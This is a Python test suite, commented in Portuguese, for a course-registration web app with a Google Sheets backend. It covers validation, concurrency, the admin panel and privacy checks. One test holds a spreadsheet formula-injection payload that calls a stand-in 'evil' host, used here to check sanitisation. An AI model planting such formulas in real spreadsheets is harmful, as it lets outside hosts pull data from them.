"""
tests/run_tests.py — Suite Automatizada de Testes QA (25 Verificações Reais)

Executa validações reais sobre:
  - Todos os 16 Agent Skills (.agents/skills/*/SKILL.md e YAML frontmatter);
  - Regras de validação e normalização (+258, idade 12-99, nome, email, contacto, curso, horário, consentimento);
  - Segurança anti-Formula Injection, Honeypot e isolamento total de lazarjeremias@gmail.com;
  - Concorrência real (10 threads simultâneas contra o motor transaccional sem colisão de IDs TEO-AAAA-NNNN);
  - Autenticação, alteração de estados e actualização de CONFIGURACOES no Painel do Administrador;
  - Integridade do bundle Google Apps Script em dist/gas/.

Nota: Limpa automaticamente db/local_dev_db.json no final para não deixar dados fictícios.
"""

from __future__ import annotations
import concurrent.futures
import json
import re
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "scripts"))

import dev_server  # noqa: E402


class TestRunner:
    def __init__(self):
        self.passed = 0
        self.failed = 0
        self.results: list[tuple[str, bool, str]] = []

    def check(self, name: str, condition: bool, detail: str = ""):
        if condition:
            self.passed += 1
            self.results.append((name, True, detail))
            print(f"  [PASS] {name}")
        else:
            self.failed += 1
            self.results.append((name, False, detail))
            print(f"  [FAIL] {name} -> {detail}")


def make_valid_payload(**overrides) -> dict:
    base = {
        "nomeCompleto": "João Mateus Mondlane",
        "sexo": "Masculino",
        "idade": 25,
        "classe": "Ensino Técnico/Superior",
        "telefone": "84 360 8914",
        "email": "joao.mondlane@exemplo.org.mz",
        "curso": "Teologia Básica",
        "horario": "Meio da semana (18h00 às 20h00)",
        "consentimento": True,
        "website_url": "",
    }
    base.update(overrides)
    return base


def run_all_tests() -> int:
    tr = TestRunner()

    # Isolar ficheiro temporário de BD para não sujar ambiente
    if dev_server.DB_PATH.exists():
        dev_server.DB_PATH.unlink()

    try:
        print("=== 1. AUDITORIA DE SKILLS E ESTRUTURA (.agents/skills/) ===")
        skills_dir = ROOT / ".agents" / "skills"
        expected_skills = [
            "project-orchestrator",
            "solution-architect",
            "clean-architecture-mvp",
            "ui-ux-designer",
            "frontend-developer",
            "form-validation",
            "apps-script-backend",
            "google-sheets-database",
            "pdf-receipt-generator",
            "email-notification",
            "whatsapp-integration",
            "admin-dashboard",
            "security-privacy",
            "qa-testing",
            "deployment-devops",
            "documentation-maintainer",
        ]
        missing_skills = []
        invalid_frontmatter = []
        for sk in expected_skills:
            sk_file = skills_dir / sk / "SKILL.md"
            if not sk_file.exists():
                missing_skills.append(sk)
            else:
                txt = sk_file.read_text(encoding="utf-8")
                if not txt.startswith("---\nname: " + sk) or "description:" not in txt:
                    invalid_frontmatter.append(sk)

        tr.check(
            "TC-00: 16 Agent Skills criados e com YAML frontmatter válido para descoberta Antigravity",
            len(missing_skills) == 0 and len(invalid_frontmatter) == 0,
            f"missing={missing_skills}, invalid={invalid_frontmatter}",
        )

        print("\n=== 2. CASOS DE TESTE FUNCIONAIS E DE VALIDAÇÃO (TC-01 a TC-12) ===")
        # TC-01: Inscrição válida completa
        res1 = dev_server.handle_submit_registration(make_valid_payload())
        tr.check(
            "TC-01: Inscrição válida completa gera TEO-2026-0001 e estado INSCRIÇÃO REGISTADA",
            res1["ok"] is True
            and res1["data"]["idInscricao"] == "TEO-2026-0001"
            and res1["data"]["telefone"] == "+258843608914"
            and res1["data"]["estadoInscricao"] == "INSCRIÇÃO REGISTADA",
            str(res1),
        )

        # TC-02: Nome incompleto
        res2 = dev_server.handle_submit_registration(make_valid_payload(nomeCompleto="João", telefone="821112233"))
        tr.check(
            "TC-02: Nome incompleto (1 palavra) rejeitado",
            res2["ok"] is False and "nomeCompleto" in res2.get("errors", {}),
            str(res2),
        )

        # TC-03: Idade inferior a 12
        res3 = dev_server.handle_submit_registration(make_valid_payload(idade=11, telefone="821112234"))
        tr.check(
            "TC-03: Idade inferior a 12 anos rejeitada",
            res3["ok"] is False and "idade" in res3.get("errors", {}),
            str(res3),
        )

        # TC-04: Idade superior a 99
        res4 = dev_server.handle_submit_registration(make_valid_payload(idade=100, telefone="821112235"))
        tr.check(
            "TC-04: Idade superior a 99 anos rejeitada",
            res4["ok"] is False and "idade" in res4.get("errors", {}),
            str(res4),
        )

        # TC-05: Telefone inválido (prefixo 81 inexistente em MZ móvel aceite)
        res5 = dev_server.handle_submit_registration(make_valid_payload(telefone="811234567"))
        tr.check(
            "TC-05: Telefone inválido (prefixo 81) rejeitado",
            res5["ok"] is False and "telefone" in res5.get("errors", {}),
            str(res5),
        )

        # TC-06: Todos os prefixos válidos de Moçambique (82..87) normalizados
        all_prefixes_ok = all(
            dev_server.normalize_moz_phone(f"{p} 123 4567") == f"+258{p}1234567"
            for p in ["82", "83", "84", "85", "86", "87"]
        )
        tr.check("TC-06: Normalização +258 exacta para prefixos 82, 83, 84, 85, 86 e 87", all_prefixes_ok)

        # TC-07: Email inválido
        res7 = dev_server.handle_submit_registration(make_valid_payload(telefone="", email="email-invalido@"))
        tr.check(
            "TC-07: Email com formato inválido rejeitado",
            res7["ok"] is False and "email" in res7.get("errors", {}),
            str(res7),
        )

        # TC-08: Ausência simultânea de telefone e email (e validação positiva só telefone / só email)
        res8_none = dev_server.handle_submit_registration(make_valid_payload(telefone="", email=""))
        res8_phone_only = dev_server.handle_submit_registration(
            make_valid_payload(nomeCompleto="Ana Maria Cossa", telefone="852223344", email="")
        )
        res8_email_only = dev_server.handle_submit_registration(
            make_valid_payload(nomeCompleto="Pedro Filipe Mabunda", telefone="", email="pedro.mabunda@exemplo.mz")
        )
        tr.check(
            "TC-08: Regra de contacto exige Telefone OU Email (bloqueia vazio duplo; aceita individual)",
            (res8_none["ok"] is False and "contacto" in res8_none.get("errors", {}))
            and res8_phone_only["ok"] is True
            and res8_email_only["ok"] is True,
        )

        # TC-09: Curso não seleccionado
        res9 = dev_server.handle_submit_registration(make_valid_payload(curso="", telefone="869998877"))
        tr.check(
            "TC-09: Curso não seleccionado rejeitado",
            res9["ok"] is False and "curso" in res9.get("errors", {}),
        )

        # TC-10: Horário não seleccionado
        res10 = dev_server.handle_submit_registration(make_valid_payload(horario="", telefone="869998877"))
        tr.check(
            "TC-10: Horário não seleccionado rejeitado",
            res10["ok"] is False and "horario" in res10.get("errors", {}),
        )

        # TC-11: Consentimento não assinalado
        res11 = dev_server.handle_submit_registration(make_valid_payload(consentimento=False, telefone="869998877"))
        tr.check(
            "TC-11: Submissão sem consentimento de dados pessoais rejeitada",
            res11["ok"] is False and "consentimento" in res11.get("errors", {}),
        )

        # TC-12: Submissão repetida (mesmo nome + curso + contacto)
        res12 = dev_server.handle_submit_registration(make_valid_payload())
        tr.check(
            "TC-12: Protecção contra submissão repetida bloqueia duplicado",
            res12["ok"] is False and res12["code"] == "DUPLICATE_REGISTRATION",
            str(res12),
        )

        print("\n=== 3. CONCORRÊNCIA, SEGURANÇA E PRIVACIDADE (TC-13 a TC-19) ===")
        # TC-13: 10 submissões concorrentes em paralelo -> 10 IDs únicos sem colisão
        def submit_worker(idx: int):
            letters = ["A", "B", "C", "D", "E", "F", "G", "H", "I", "J"][idx]
            return dev_server.handle_submit_registration(
                make_valid_payload(
                    nomeCompleto=f"Candidato Teste Letra{letters} Sitoe",
                    telefone=f"8477700{idx:02d}",
                    email=f"cand{idx}@teste.mz",
                )
            )

        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as pool:
            conc_results = list(pool.map(submit_worker, range(10)))

        conc_ids = [r["data"]["idInscricao"] for r in conc_results if r.get("ok")]
        tr.check(
            "TC-13: 10 submissões simultâneas geram 10 IDs sequenciais únicos sem colisão",
            len(conc_ids) == 10 and len(set(conc_ids)) == 10,
            f"IDs gerados: {sorted(conc_ids)}",
        )

        # TC-14: Sanitização contra Formula Injection
        malicious = "=IMPORTXML('http://evil','//a')"
        tr.check(
            "TC-14: Protecção Formula Injection prefixa apóstrofo em =, +, -, @",
            dev_server.sanitize_for_sheet(malicious).startswith("'=")
            and dev_server.sanitize_for_sheet("+258843608914") == "'+258843608914"
            and dev_server.sanitize_for_sheet("-cmd").startswith("'-")
            and dev_server.sanitize_for_sheet("@sum").startswith("'@"),
        )

        # TC-15: Honeypot bloqueia bots
        res_bot = dev_server.handle_submit_registration(
            make_valid_payload(nomeCompleto="Bot Spam", telefone="871234567", website_url="http://spam.bot")
        )
        tr.check("TC-15: Honeypot oculto bloqueia submissões automatizadas", res_bot["ok"] is False)

        # TC-16: Auditoria estrita de privacidade — ZERO ocorrência de lazarjeremias@gmail.com em ficheiros públicos/PDF
        public_paths = [
            ROOT / "config" / "app.config.js",
            ROOT / "frontend" / "index.html",
            ROOT / "frontend" / "css" / "styles.css",
            ROOT / "frontend" / "js" / "public-app.js",
            ROOT / "admin" / "index.html",
            ROOT / "admin" / "js" / "admin-app.js",
            ROOT / "manage_pdf" / "pdf-receipt-client.js",
            ROOT / "manage_pdf" / "pdf-receipt-template.html",
            ROOT / "utils" / "validators.js",
            ROOT / "utils" / "sanitizers.js",
            ROOT / "utils" / "whatsapp.js",
            ROOT / "controls" / "api.client.js",
            ROOT / "controls" / "registration.controller.js",
            ROOT / "controls" / "admin.controller.js",
            ROOT / "dist" / "gas" / "IndexView.html",
            ROOT / "dist" / "gas" / "AdminView.html",
        ]
        leaked_files = []
        for p in public_paths:
            if p.exists() and "lazarjeremias@gmail.com" in p.read_text(encoding="utf-8"):
                leaked_files.append(p.relative_to(ROOT).as_posix())

        pub_api_json = json.dumps(dev_server.build_public_config(dev_server.ensure_local_db()["CONFIGURACOES"]))
        tr.check(
            "TC-16: Privacidade absoluta — lazarjeremias@gmail.com ausente de todo HTML/JS/PDF/API pública",
            len(leaked_files) == 0 and "lazarjeremias@gmail.com" not in pub_api_json,
            f"leaked={leaked_files}",
        )

        # TC-17: Proibição de fetch mode: 'no-cors'
        api_client_code = (ROOT / "controls" / "api.client.js").read_text(encoding="utf-8")
        # Remover comentários antes de verificar código executável
        executable_js = re.sub(r"//.*|/\*[\s\S]*?\*/", "", api_client_code)
        tr.check(
            "TC-17: Cliente de API não utiliza mode: 'no-cors'",
            "no-cors" not in executable_js,
        )

        # TC-18: Resposta pública de inscrição não expõe pdfLinkPrivado
        tr.check(
            "TC-18: Resposta pública de inscrição não expõe pdfLinkPrivado do Google Drive",
            "pdfLinkPrivado" not in res1["data"],
        )

        # TC-19: Link WhatsApp oficial +258843608914 gerado correctamente
        tr.check(
            "TC-19: Link WhatsApp oficial aponta para https://wa.me/258843608914 com ID da inscrição",
            res1["data"]["whatsappConfirmUrl"].startswith("https://wa.me/258843608914?text=")
            and "TEO-2026-0001" in res1["data"]["whatsappConfirmUrl"],
        )

        print("\n=== 4. PAINEL DO ADMINISTRADOR, CONFIGURAÇÕES E BUNDLE GAS (TC-20 a TC-24) ===")
        # TC-20: Bloqueio de acesso não autenticado ao Admin
        unauth = dev_server.handle_admin_action({"subAction": "getDashboardData", "sessionToken": ""})
        tr.check("TC-20: Painel Admin bloqueia pedidos sem token/sessão válida", unauth["ok"] is False)

        # TC-21: Login Admin + Listagem das 13 inscrições criadas nos testes
        login_res = dev_server.handle_admin_action(
            {"subAction": "login", "data": {"pin": dev_server.LOCAL_ADMIN_PIN}}
        )
        tok = login_res.get("data", {}).get("sessionToken", "")
        tr.check(
            "TC-21: Login Admin com PIN válido autentica e carrega inscrições",
            login_res["ok"] is True and len(tok) > 20 and len(login_res["data"]["registrations"]) == 13,
        )

        # TC-22: Alterar estado para ADMITIDO no Admin
        upd_res = dev_server.handle_admin_action(
            {
                "subAction": "updateStatus",
                "sessionToken": tok,
                "data": {
                    "idInscricao": "TEO-2026-0001",
                    "estadoInscricao": "ADMITIDO",
                    "observacoes": "Documentação validada pela secretaria",
                },
            }
        )
        dash_after = dev_server.handle_admin_action({"subAction": "getDashboardData", "sessionToken": tok})
        rec_0001 = next(r for r in dash_after["data"]["registrations"] if r["idInscricao"] == "TEO-2026-0001")
        tr.check(
            "TC-22: Alteração de estado para ADMITIDO persiste com observações",
            upd_res["ok"] is True and rec_0001["estadoInscricao"] == "ADMITIDO",
        )

        # TC-23: Encerrar inscrições via Admin -> bloqueia novas submissões públicas
        dev_server.handle_admin_action(
            {
                "subAction": "updateConfig",
                "sessionToken": tok,
                "data": {"settings": {"INSCRICOES_ABERTAS": "NAO"}},
            }
        )
        res_closed = dev_server.handle_submit_registration(
            make_valid_payload(nomeCompleto="Maria Teste Fechado", telefone="845556677")
        )
        tr.check(
            "TC-23: Encerrar inscrições em CONFIGURACOES bloqueia imediatamente novas submissões",
            res_closed["ok"] is False and res_closed["code"] == "REGISTRATIONS_CLOSED",
        )

        # TC-24: Integridade do pacote Google Apps Script em dist/gas/
        required_gas_files = [
            "appsscript.json",
            "Code.gs",
            "Config.gs",
            "Registration.gs",
            "Database.gs",
            "PDF.gs",
            "Email.gs",
            "WhatsApp.gs",
            "Admin.gs",
            "Security.gs",
            "Utils.gs",
            "LogoData.gs",
            "IndexView.html",
            "AdminView.html",
        ]
        missing_gas = [f for f in required_gas_files if not (ROOT / "dist" / "gas" / f).exists()]
        tr.check(
            "TC-24: Bundle dist/gas/ contém todos os 14 ficheiros prontos para deploy no Apps Script",
            len(missing_gas) == 0,
            f"missing={missing_gas}",
        )

    finally:
        # Regra: Não deixar dados fictícios persistidos
        if dev_server.DB_PATH.exists():
            dev_server.DB_PATH.unlink()

    print("\n=================================================================")
    print(f" RESULTADO FINAL QA: {tr.passed} APROVADOS | {tr.failed} FALHADOS")
    print("=================================================================")
    return 0 if tr.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(run_all_tests())
